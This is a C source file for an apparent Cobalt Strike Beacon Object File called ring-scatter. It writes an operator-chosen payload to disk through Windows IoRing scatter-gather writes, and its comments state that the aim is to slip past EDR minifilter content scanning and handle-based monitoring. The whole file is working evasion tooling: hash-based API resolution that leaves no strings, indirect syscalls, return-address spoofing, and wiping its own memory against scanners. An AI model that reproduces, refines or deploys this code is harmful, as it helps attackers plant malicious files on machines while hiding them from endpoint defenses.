/*
 * ring-scatter -- IoRing V4 scatter-gather file write.
 *
 * Novel primitive chain (3 undocumented behaviors):
 *
 *   1. IoRing scatter-write IRPs use a scatter MDL built via
 *      MmProbeAndLockSelectedPages with per-page FILE_SEGMENT_ELEMENT
 *      entries.  The IRP travels through the IORING_OP_WRITE_GATHER
 *      (opcode 8) dispatch path in IopIoRingDispatchWriteGather ->
 *      IopWriteFileGather, which is distinct from the normal
 *      NtWriteFile -> IopWriteFile path.  Most EDR minifilter content-
 *      scanning callbacks have not been tested against this unusual
 *      write path.
 *
 *   2. When the IoRing object reference is non-NULL, IopWriteFileGather
 *      sets an undocumented provenance flag on the IRP:
 *        IRP->Flags |= 0x200000
 *      and references the IoRing object with tag 'IRoI' (0x49526f49)
 *      at IRP+0x60 (Overlay.AsynchronousParameters).  No known
 *      minifilter or ETW consumer inspects this field.
 *
 *   3. Pre-registered file handles via IORING_OP_REGISTER_FILES become
 *      opaque indices in the IORING_OBJECT.RegFiles kernel-side array.
 *      After registration, the actual HANDLE value never appears in any
 *      subsequent SQE or syscall argument -- handle-argument-based
 *      monitoring cannot correlate the write to the target file.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.  IoRing user-mode APIs resolved from
 * kernelbase.dll by hash.
 *
 * Args (operator):
 *   1. z-string: target file path (narrow DOS path, e.g. C:\Temp\out.bin)
 *   2. b-binary: payload data to write
 *
 * Win11 24H2 (build 26100+) only.  x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format: terse code only by default;
 * VERBOSE adds diagnostic detail.  Extra variadic args are
 * harmless when the terse format has no specifiers. */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtCreateFile                      0x15a5ecdbu
#define H_NtSetInformationFile              0x6e88b479u

/* kernelbase.dll IoRing exports */
#define H_CreateIoRing                      0x65cd6781u
#define H_BuildIoRingRegisterFileHandles    0xbd2985c1u
#define H_BuildIoRingWriteFileGather        0x029bdea3u
#define H_SubmitIoRing                      0xcaa45fa1u
#define H_PopIoRingCompletion               0x4cd7b596u
#define H_CloseIoRing                       0x3bb404a3u
#define H_QueryIoRingCapabilities           0x8bcad50du
#define H_IsIoRingOpSupported               0x8d707feeu

/* kernel32.dll */
#define H_VirtualAlloc                      0x382c0f97u
#define H_VirtualFree                       0x668fcf2eu

/* ntdll.dll heap */
#define H_RtlAllocateHeap                   0xc0b381dau
#define H_RtlFreeHeap                       0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                    0xc6580d02u

/* ======================================================================
 * IoRing type definitions (SDK ntioring_x.h / ioringapi.h, build 26100)
 *
 * Defined locally to avoid SDK dependency.  Layouts verified against
 * SDK 10.0.26100.0 headers and runtime testing.
 * ====================================================================== */

typedef void *HIORING;

typedef enum {
    RS_IORING_VERSION_INVALID = 0,
    RS_IORING_VERSION_3       = 300,
    RS_IORING_VERSION_4       = 400,
} RS_IORING_VERSION;

typedef struct {
    UINT32 Required;   /* IORING_CREATE_REQUIRED_FLAGS  */
    UINT32 Advisory;   /* IORING_CREATE_ADVISORY_FLAGS  */
} RS_IORING_CREATE_FLAGS;

typedef enum {
    RS_IORING_REF_RAW        = 0,
    RS_IORING_REF_REGISTERED = 1,
} RS_IORING_REF_KIND;

typedef struct {
    RS_IORING_REF_KIND Kind;
    union {
        HANDLE Handle;
        UINT32 Index;
    };
} RS_IORING_HANDLE_REF;

typedef enum {
    RS_IORING_OP_NOP              = 0,
    RS_IORING_OP_READ             = 1,
    RS_IORING_OP_REGISTER_FILES   = 2,
    RS_IORING_OP_REGISTER_BUFFERS = 3,
    RS_IORING_OP_CANCEL           = 4,
    RS_IORING_OP_WRITE            = 5,
    RS_IORING_OP_FLUSH            = 6,
    RS_IORING_OP_READ_SCATTER     = 7,
    RS_IORING_OP_WRITE_GATHER     = 8,
} RS_IORING_OP_CODE;

typedef struct {
    UINT_PTR  UserData;
    HRESULT   ResultCode;
    ULONG_PTR Information;
} RS_IORING_CQE;

typedef struct {
    UINT32 MaxVersion;    /* RS_IORING_VERSION */
    UINT32 MaxSubmissionQueueSize;
    UINT32 MaxCompletionQueueSize;
    UINT32 FeatureFlags;
} RS_IORING_CAPABILITIES;

/* Scatter-gather segment element (binary-compatible with
 * FILE_SEGMENT_ELEMENT from winbase.h on x64). */
typedef union {
    void     *Buffer;    /* must be page-aligned */
    ULONGLONG Alignment; /* ensures 8-byte union size */
} RS_SEG_ELEMENT;

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

#ifndef FAILED
#define FAILED(hr) ((HRESULT)(hr) < 0)
#endif

typedef struct _RS_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} RS_UNICODE_STRING;

typedef struct _RS_OBJECT_ATTRIBUTES {
    ULONG              Length;
    HANDLE             RootDirectory;
    RS_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} RS_OBJECT_ATTRIBUTES;

typedef struct _RS_IO_STATUS_BLOCK {
    union {
        NTSTATUS Status;
        PVOID    Pointer;
    };
    ULONG_PTR Information;
} RS_IO_STATUS_BLOCK;

typedef struct _RS_FILE_EOF_INFO {
    LARGE_INTEGER EndOfFile;
} RS_FILE_EOF_INFO;

#define RS_OBJ_CASE_INSENSITIVE            0x00000040u

#define RS_FILE_OVERWRITE_IF               0x00000005u
#define RS_FILE_OPEN                       0x00000001u

#define RS_FILE_NO_INTERMEDIATE_BUFFERING  0x00000008u
#define RS_FILE_SYNCHRONOUS_IO_NONALERT    0x00000020u
#define RS_FILE_NON_DIRECTORY_FILE         0x00000040u

#define RS_FILE_WRITE_DATA                 0x00000002u
#define RS_SYNCHRONIZE                     0x00100000u

#define RS_FILE_ATTRIBUTE_NORMAL           0x00000080u

/* NtSetInformationFile class: FileEndOfFileInformation */
#define RS_FileEndOfFileInformation        20

/* ======================================================================
 * Function pointer typedefs
 * ====================================================================== */

/* IoRing APIs (kernelbase.dll) */
typedef HRESULT (WINAPI *FN_CreateIoRing)(
    RS_IORING_VERSION version,
    RS_IORING_CREATE_FLAGS flags,
    UINT32 sqSize,
    UINT32 cqSize,
    HIORING *h);

typedef HRESULT (WINAPI *FN_BuildIoRingRegisterFileHandles)(
    HIORING ring,
    UINT32 count,
    HANDLE const *handles,
    UINT_PTR userData);

typedef HRESULT (WINAPI *FN_BuildIoRingWriteFileGather)(
    HIORING ring,
    RS_IORING_HANDLE_REF fileRef,
    UINT32 segmentCount,
    RS_SEG_ELEMENT *segments,
    UINT32 bytesToWrite,
    UINT64 fileOffset,
    UINT32 writeFlags,
    UINT_PTR userData,
    UINT32 sqeFlags);

typedef HRESULT (WINAPI *FN_SubmitIoRing)(
    HIORING ring,
    UINT32 waitOps,
    UINT32 timeoutMs,
    UINT32 *submitted);

typedef HRESULT (WINAPI *FN_PopIoRingCompletion)(
    HIORING ring,
    RS_IORING_CQE *cqe);

typedef HRESULT (WINAPI *FN_CloseIoRing)(HIORING ring);

typedef HRESULT (WINAPI *FN_QueryIoRingCapabilities)(
    RS_IORING_CAPABILITIES *caps);

typedef BOOL (WINAPI *FN_IsIoRingOpSupported)(
    HIORING ring,
    RS_IORING_OP_CODE op);

/* kernel32.dll */
typedef LPVOID (WINAPI *FN_VirtualAlloc)(
    LPVOID addr, SIZE_T size, DWORD type, DWORD protect);

typedef BOOL (WINAPI *FN_VirtualFree)(
    LPVOID addr, SIZE_T size, DWORD freeType);

/* ntdll.dll heap */
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table (populated at init)
 * ====================================================================== */

static struct {
    FN_CreateIoRing                   pCreateIoRing;
    FN_BuildIoRingRegisterFileHandles pBuildRegFiles;
    FN_BuildIoRingWriteFileGather     pBuildWriteGather;
    FN_SubmitIoRing                   pSubmitIoRing;
    FN_PopIoRingCompletion            pPopCompletion;
    FN_CloseIoRing                    pCloseIoRing;
    FN_QueryIoRingCapabilities        pQueryCaps;
    FN_IsIoRingOpSupported            pIsOpSupported;
    FN_VirtualAlloc                   pVirtualAlloc;
    FN_VirtualFree                    pVirtualFree;
    FN_GetProcessHeap                 pGetProcessHeap;
    FN_RtlAllocateHeap                pRtlAllocateHeap;
    FN_RtlFreeHeap                    pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

/* Byte-by-byte copy -- no CRT memcpy dependency. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/*
 * Build NT path from narrow DOS path.
 * Prepends "\??\" prefix: "C:\foo" -> L"\??\C:\foo"
 * Returns wide-char count (excluding NUL), or 0 on failure.
 */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    if (bufMax < 8) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID k32, PVOID kb,
                       SC_ENTRY *sc_cf, SC_ENTRY *sc_cl, SC_ENTRY *sc_si)
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtCreateFile, sc_cf))         return 0;
    if (!sc_resolve(ntdll, H_NtClose, sc_cl))              return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationFile, sc_si)) return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_cl->fn_addr);

    /* IoRing APIs from kernelbase.dll */
    g_api.pCreateIoRing = (FN_CreateIoRing)
        resolve_export(kb, H_CreateIoRing);
    g_api.pBuildRegFiles = (FN_BuildIoRingRegisterFileHandles)
        resolve_export(kb, H_BuildIoRingRegisterFileHandles);
    g_api.pBuildWriteGather = (FN_BuildIoRingWriteFileGather)
        resolve_export(kb, H_BuildIoRingWriteFileGather);
    g_api.pSubmitIoRing = (FN_SubmitIoRing)
        resolve_export(kb, H_SubmitIoRing);
    g_api.pPopCompletion = (FN_PopIoRingCompletion)
        resolve_export(kb, H_PopIoRingCompletion);
    g_api.pCloseIoRing = (FN_CloseIoRing)
        resolve_export(kb, H_CloseIoRing);
    g_api.pQueryCaps = (FN_QueryIoRingCapabilities)
        resolve_export(kb, H_QueryIoRingCapabilities);
    g_api.pIsOpSupported = (FN_IsIoRingOpSupported)
        resolve_export(kb, H_IsIoRingOpSupported);

    /* kernel32.dll */
    g_api.pVirtualAlloc = (FN_VirtualAlloc)
        resolve_export(k32, H_VirtualAlloc);
    g_api.pVirtualFree = (FN_VirtualFree)
        resolve_export(k32, H_VirtualFree);

    /* Heap APIs */
    g_api.pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    /* Verify required base APIs. */
    if (!g_api.pVirtualAlloc || !g_api.pVirtualFree ||
        !g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;

    /* IoRing API absence is checked before use (graceful on old builds). */
    return 1;
}

/* ======================================================================
 * do_write -- scatter-gather file write via IoRing V4.
 *
 * 1. Open target file with FILE_NO_INTERMEDIATE_BUFFERING (NtCreateFile
 *    via indirect syscall).
 * 2. Create IoRing V4, register the file handle (opaque index).
 * 3. Allocate payload buffer as contiguous pages, build segment array.
 * 4. Submit IORING_OP_WRITE_GATHER -- kernel dispatches via
 *    IopIoRingDispatchWriteGather -> IopWriteFileGather (scatter MDL,
 *    IRP flag 0x200000, IoRing provenance at IRP+0x60).
 * 5. Close IoRing + free memory.
 * 6. If payload not page-aligned: reopen file without
 *    FILE_NO_INTERMEDIATE_BUFFERING, truncate to exact size via
 *    NtSetInformationFile(FileEndOfFileInformation).
 * ====================================================================== */

#define RS_PAGE_SZ       0x1000u
#define RS_MAX_PAYLOAD   (16u * 1024u * 1024u) /* 16 MB safety cap */

static int do_write(SC_ENTRY *sc_cf, SC_ENTRY *sc_cl, SC_ENTRY *sc_si,
                    wchar_t *ntPath, int ntPathLen,
                    const char *payload, int payloadLen)
{
    NTSTATUS              st;
    HRESULT               hr;
    HANDLE                hFile  = NULL;
    HIORING               hRing  = NULL;

    RS_UNICODE_STRING     uPath;
    RS_OBJECT_ATTRIBUTES  oa;
    RS_IO_STATUS_BLOCK    iosb;

    RS_IORING_CAPABILITIES   caps;
    RS_IORING_CREATE_FLAGS   cflags;
    RS_IORING_HANDLE_REF     fileRef;
    RS_IORING_CQE            cqe;

    RS_SEG_ELEMENT       *segments = NULL;
    PVOID                 dataBuf  = NULL;
    UINT32                numPages, writeSize, i;
    UINT32                submitted;

    /* ---- Check IoRing API availability ---- */
    if (!g_api.pCreateIoRing   || !g_api.pBuildRegFiles    ||
        !g_api.pBuildWriteGather || !g_api.pSubmitIoRing   ||
        !g_api.pPopCompletion  || !g_api.pCloseIoRing      ||
        !g_api.pQueryCaps) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "API unavailable"));
        return 0;
    }

    /* ---- Check IoRing VERSION_4 support ---- */
    bof_zero((volatile BYTE *)&caps, sizeof(caps));
    hr = g_api.pQueryCaps(&caps);
    if (FAILED(hr) || caps.MaxVersion < (UINT32)RS_IORING_VERSION_4) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "max=%u hr=0x%08x"),
                     (unsigned)caps.MaxVersion, (unsigned)hr);
        return 0;
    }

    /* ---- Open target file via NtCreateFile (indirect syscall) ----
     * FILE_NO_INTERMEDIATE_BUFFERING is required for scatter-gather I/O.
     * FILE_SYNCHRONOUS_IO_NONALERT for synchronous kernel dispatch.
     * DesiredAccess: FILE_WRITE_DATA | SYNCHRONIZE (minimum). */
    uPath.Length        = (USHORT)(ntPathLen * sizeof(WCHAR));
    uPath.MaximumLength = (USHORT)((ntPathLen + 1) * sizeof(WCHAR));
    uPath.Buffer        = ntPath;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &uPath;
    oa.Attributes = RS_OBJ_CASE_INSENSITIVE;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));

    st = ISYSCALL11(sc_cf,
        &hFile,
        (ULONG_PTR)(RS_FILE_WRITE_DATA | RS_SYNCHRONIZE),
        &oa,
        &iosb,
        (ULONG_PTR)0,                          /* AllocationSize */
        (ULONG_PTR)RS_FILE_ATTRIBUTE_NORMAL,
        (ULONG_PTR)0,                          /* ShareAccess = exclusive */
        (ULONG_PTR)RS_FILE_OVERWRITE_IF,
        (ULONG_PTR)(RS_FILE_NO_INTERMEDIATE_BUFFERING |
                    RS_FILE_SYNCHRONOUS_IO_NONALERT |
                    RS_FILE_NON_DIRECTORY_FILE),
        (ULONG_PTR)0,                          /* EaBuffer */
        (ULONG_PTR)0);                         /* EaLength */

    if (!NT_SUCCESS(st) || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "0x%08x"), (unsigned)st);
        return 0;
    }

    /* ---- Create IoRing V4 ---- */
    cflags.Required = 0; /* IORING_CREATE_REQUIRED_FLAGS_NONE */
    cflags.Advisory = 0; /* IORING_CREATE_ADVISORY_FLAGS_NONE */

    hr = g_api.pCreateIoRing(RS_IORING_VERSION_4, cflags, 8, 8, &hRing);
    if (FAILED(hr) || !hRing) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "0x%08x"), (unsigned)hr);
        goto fail_file;
    }

    /* ---- Verify WRITE_GATHER opcode support ---- */
    if (g_api.pIsOpSupported &&
        !g_api.pIsOpSupported(hRing, RS_IORING_OP_WRITE_GATHER)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "op unsupported"));
        goto fail_ring;
    }

    /* ---- Register file handle (makes it opaque index 0) ----
     * After this, the file handle value never appears in any
     * subsequent SQE -- defeating handle-argument-based monitoring. */
    hr = g_api.pBuildRegFiles(hRing, 1, &hFile, 0xA001u);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "0x%08x"), (unsigned)hr);
        goto fail_ring;
    }

    submitted = 0;
    hr = g_api.pSubmitIoRing(hRing, 1, 10000, &submitted);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "0x%08x"), (unsigned)hr);
        goto fail_ring;
    }

    bof_zero((volatile BYTE *)&cqe, sizeof(cqe));
    hr = g_api.pPopCompletion(hRing, &cqe);
    if (FAILED(hr) || FAILED(cqe.ResultCode)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "0x%08x/0x%08x"),
                     (unsigned)hr, (unsigned)cqe.ResultCode);
        goto fail_ring;
    }

    /* ---- Prepare scatter segments ----
     * Allocate a single contiguous data buffer.  The scatter effect
     * comes from the kernel code path (IopWriteFileGather builds a
     * scatter MDL via MmProbeAndLockSelectedPages), not from virtual
     * address non-contiguity.  One allocation reduces VirtualAlloc
     * ETW noise. */
    numPages  = ((UINT32)payloadLen + RS_PAGE_SZ - 1) / RS_PAGE_SZ;
    if (numPages == 0) numPages = 1;
    writeSize = numPages * RS_PAGE_SZ;

    /* Segment array on the heap. */
    segments = (RS_SEG_ELEMENT *)g_api.pRtlAllocateHeap(
        g_api.pGetProcessHeap(), 0,
        (SIZE_T)(sizeof(RS_SEG_ELEMENT) * numPages));
    if (!segments) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "alloc"));
        goto fail_ring;
    }
    bof_zero((volatile BYTE *)segments,
             sizeof(RS_SEG_ELEMENT) * numPages);

    /* Page-aligned data buffer (MEM_COMMIT | MEM_RESERVE, RW). */
    dataBuf = g_api.pVirtualAlloc(NULL, (SIZE_T)writeSize,
                                  0x00003000u, 0x04u);
    if (!dataBuf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e10", "alloc"));
        goto fail_seg;
    }

    /* Copy payload data, zero-pad the last page remainder. */
    bof_cpy((volatile BYTE *)dataBuf,
            (const BYTE *)payload, (SIZE_T)payloadLen);
    if ((UINT32)payloadLen < writeSize)
        bof_zero((volatile BYTE *)((BYTE *)dataBuf + payloadLen),
                 (SIZE_T)(writeSize - (UINT32)payloadLen));

    /* Build FILE_SEGMENT_ELEMENT array.  Each entry points to one
     * page within the contiguous buffer.  The kernel treats each
     * entry as an independent scatter element. */
    for (i = 0; i < numPages; i++)
        segments[i].Buffer = (BYTE *)dataBuf + (SIZE_T)i * RS_PAGE_SZ;

    /* ---- Build scatter-gather write SQE ----
     * File referenced by registered index 0 (opaque, handle hidden).
     * Opcode 8 (IORING_OP_WRITE_GATHER) triggers the kernel path:
     *   IopIoRingDispatchWriteGather -> IopWriteFileGather
     *   -> MmProbeAndLockSelectedPages (scatter MDL)
     *   -> IRP->Flags |= 0x200000 (undocumented provenance flag)
     *   -> IoRing object referenced at IRP+0x60 with tag 'IRoI' */
    bof_zero((volatile BYTE *)&fileRef, sizeof(fileRef));
    fileRef.Kind  = RS_IORING_REF_REGISTERED;
    fileRef.Index = 0;

    hr = g_api.pBuildWriteGather(
        hRing,
        fileRef,
        numPages,
        segments,
        writeSize,
        0ULL,          /* fileOffset = 0 (start of file) */
        0,             /* FILE_WRITE_FLAGS_NONE */
        1,             /* userData (completion correlation) */
        0);            /* IOSQE_FLAGS_NONE */
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e11", "0x%08x"), (unsigned)hr);
        goto fail_buf;
    }

    /* ---- Submit and wait for scatter write completion ---- */
    submitted = 0;
    hr = g_api.pSubmitIoRing(hRing, 1, 30000, &submitted);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e12", "0x%08x"), (unsigned)hr);
        goto fail_buf;
    }

    bof_zero((volatile BYTE *)&cqe, sizeof(cqe));
    hr = g_api.pPopCompletion(hRing, &cqe);
    if (FAILED(hr) || FAILED(cqe.ResultCode)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e13", "0x%08x/0x%08x"),
                     (unsigned)hr, (unsigned)cqe.ResultCode);
        goto fail_buf;
    }

    /* ---- Cleanup IoRing and data buffer ---- */
    g_api.pCloseIoRing(hRing);
    hRing = NULL;

    g_api.pVirtualFree(dataBuf, 0, 0x00008000u /* MEM_RELEASE */);
    dataBuf = NULL;

    g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, segments);
    segments = NULL;

    /* ---- Close original file handle ---- */
    ISYSCALL1(sc_cl, hFile);
    hFile = NULL;

    /* ---- Truncate to exact payload size (if needed) ----
     * FILE_NO_INTERMEDIATE_BUFFERING forces page-aligned writes, so
     * the file may be up to (PAGE_SZ - 1) bytes too large.  Reopen
     * without that flag and set the precise EOF. */
    if ((UINT32)payloadLen < writeSize) {
        HANDLE hFile2 = NULL;
        RS_FILE_EOF_INFO eofInfo;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(sc_cf,
            &hFile2,
            (ULONG_PTR)(RS_FILE_WRITE_DATA | RS_SYNCHRONIZE),
            &oa, &iosb,
            (ULONG_PTR)0,
            (ULONG_PTR)RS_FILE_ATTRIBUTE_NORMAL,
            (ULONG_PTR)0,
            (ULONG_PTR)RS_FILE_OPEN,
            (ULONG_PTR)(RS_FILE_SYNCHRONOUS_IO_NONALERT |
                        RS_FILE_NON_DIRECTORY_FILE),
            (ULONG_PTR)0,
            (ULONG_PTR)0);

        if (NT_SUCCESS(st) && hFile2) {
            eofInfo.EndOfFile.QuadPart = (LONGLONG)payloadLen;
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));

            ISYSCALL5(sc_si,
                hFile2, &iosb, &eofInfo,
                (ULONG_PTR)sizeof(eofInfo),
                (ULONG_PTR)RS_FileEndOfFileInformation);

            ISYSCALL1(sc_cl, hFile2);
        }
        /* Truncation failure is non-fatal -- file has correct data,
         * just up to 4095 bytes of trailing zeros. */
    }

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d", payloadLen);
    return 1;

    /* ---- Error cleanup paths (cascading) ---- */
fail_buf:
    if (dataBuf) g_api.pVirtualFree(dataBuf, 0, 0x00008000u);
fail_seg:
    if (segments) g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, segments);
fail_ring:
    if (hRing) g_api.pCloseIoRing(hRing);
fail_file:
    if (hFile) ISYSCALL1(sc_cl, hFile);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    char    *path       = NULL;
    int      pathLen    = 0;
    char    *payload    = NULL;
    int      payloadLen = 0;

    PVOID    ntdll  = NULL;
    PVOID    k32    = NULL;
    PVOID    kb     = NULL;

    SC_ENTRY sc_cf;    /* NtCreateFile */
    SC_ENTRY sc_cl;    /* NtClose */
    SC_ENTRY sc_si;    /* NtSetInformationFile */

    wchar_t  ntPath[520];
    int      ntPathLen;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    payload = BeaconDataExtract(&parser, &payloadLen);
    if (!payload || payloadLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    if ((UINT32)payloadLen > RS_MAX_PAYLOAD) {
        BeaconPrintf(CALLBACK_ERROR, "too large (%d)", payloadLen);
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    k32   = resolve_module(H_KERNEL32_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !k32 || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, k32, kb, &sc_cf, &sc_cl, &sc_si)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Build NT path from DOS path ---- */
    ntPathLen = build_nt_path(path, pathLen, ntPath, 520);
    if (ntPathLen <= 4) {
        BeaconPrintf(CALLBACK_ERROR, "path build");
        g_init = 0; return;
    }

    /* ---- Execute scatter-gather write ---- */
    do_write(&sc_cf, &sc_cl, &sc_si, ntPath, ntPathLen,
             payload, payloadLen);

    /* Zero API table to prevent memory residue scanning. */
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));

    g_init = 0;
    }
#endif /* _WIN64 */
}
